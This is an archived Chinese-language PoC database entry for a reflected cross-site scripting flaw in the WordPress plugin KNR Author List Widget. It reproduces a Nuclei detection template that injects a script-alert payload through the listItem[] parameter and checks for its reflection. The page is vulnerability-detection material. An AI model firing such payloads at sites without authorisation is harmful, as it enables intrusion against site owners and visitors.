---
title: 'knr-widget-xss: KNR Author List Widget - Cross-site Scripting'
cve: ''
severity: 中危
type: ''
vendor: ''
product: KNR Author List Widget
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/knr-widget-xss.yaml
biupoc_url: https://poc.biu.life/ti/lzy021RxP1qp0EHSlxr3jnZvaxNM0sqYoE9Y-trXcVeL25CwNdC7Ir1CPVhykkNd6Bwvjw7cKz-UwCSPAGBQosg1Ofq8bv1iUzFBq3LwYsIlyg
references:
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/knr-author-list-widget/knr-author-list-widget-311-reflected-cross-site-scripting
- https://patchstack.com/database/wordpress/plugin/knr-author-list-widget/vulnerability/wordpress-axact-author-list-widget-plugin-3-1-1-reflected-cross-site-scripting-xss-vulnerability
- https://nvd.nist.gov/vuln/detail/CVE-2025-22514
- https://access.redhat.com/security/cve/cve-2025-22514
- https://www.cve.org/CVERecord?id=CVE-2025-22514
- https://s4e.io/tools/knr-author-list-widget-cross-site-scripting
- https://cve.imfht.com/product/KNR%20Author%20List%20Widget?lang=en
- https://www.sentinelone.com/vulnerability-database/cve-2025-22514/
- https://patchstack.com/database/Wordpress/Plugin/knr-author-list-widget/vulnerabilities
---

# knr-widget-xss: KNR Author List Widget - Cross-site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lzy021RxP1qp0EHSlxr3jnZvaxNM0sqYoE9Y-trXcVeL25CwNdC7Ir1CPVhykkNd6Bwvjw7cKz-UwCSPAGBQosg1Ofq8bv1iUzFBq3LwYsIlyg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：KNR Author List Widget
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

KNR Author List Widget suffers from Cross-site Scripting (XSS) in the listItem[] parameter.

## PoC

```yaml
id: knr-widget-xss

info:
  name: KNR Author List Widget - Cross-site Scripting
  author: theamanrawat
  severity: medium
  description: |
    KNR Author List Widget suffers from Cross-site Scripting (XSS) in the listItem[] parameter.
  reference:
    - https://wordpress.org/plugins/knr-author-list-widget/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-80
  metadata:
    verified: true
    max-request: 1
  tags: xss,knr-author-list-widget,wordpress,wp,wp-plugin,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wp-content/plugins/knr-author-list-widget/knrAuthorListCustomSortSave.php?listItem[]=<script>alert(document.domain)</script>"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'item: <script>alert(document.domain)</script>'
          - 'Saved on'
        condition: and

      - type: word
        part: header
        words:
          - 'text/html'

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100f44368dc9c0cc1b0799e6ca23ab4961c42d1dcf3f72e453829d4a68347d7844402201cd321c695419da569a1646f5e3f20acab707cd8829cab1c291e390f4cd6ab60:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_knr-widget-xss-knr-author-list-widget-cross-site-scripting.yaml`](../../pocs/2025/2025_knr-widget-xss-knr-author-list-widget-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/knr-widget-xss.yaml
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/knr-author-list-widget/knr-author-list-widget-311-reflected-cross-site-scripting
- https://patchstack.com/database/wordpress/plugin/knr-author-list-widget/vulnerability/wordpress-axact-author-list-widget-plugin-3-1-1-reflected-cross-site-scripting-xss-vulnerability
- https://nvd.nist.gov/vuln/detail/CVE-2025-22514
- https://access.redhat.com/security/cve/cve-2025-22514
- https://www.cve.org/CVERecord?id=CVE-2025-22514
- https://s4e.io/tools/knr-author-list-widget-cross-site-scripting
- https://cve.imfht.com/product/KNR%20Author%20List%20Widget?lang=en
- https://www.sentinelone.com/vulnerability-database/cve-2025-22514/
- https://patchstack.com/database/Wordpress/Plugin/knr-author-list-widget/vulnerabilities
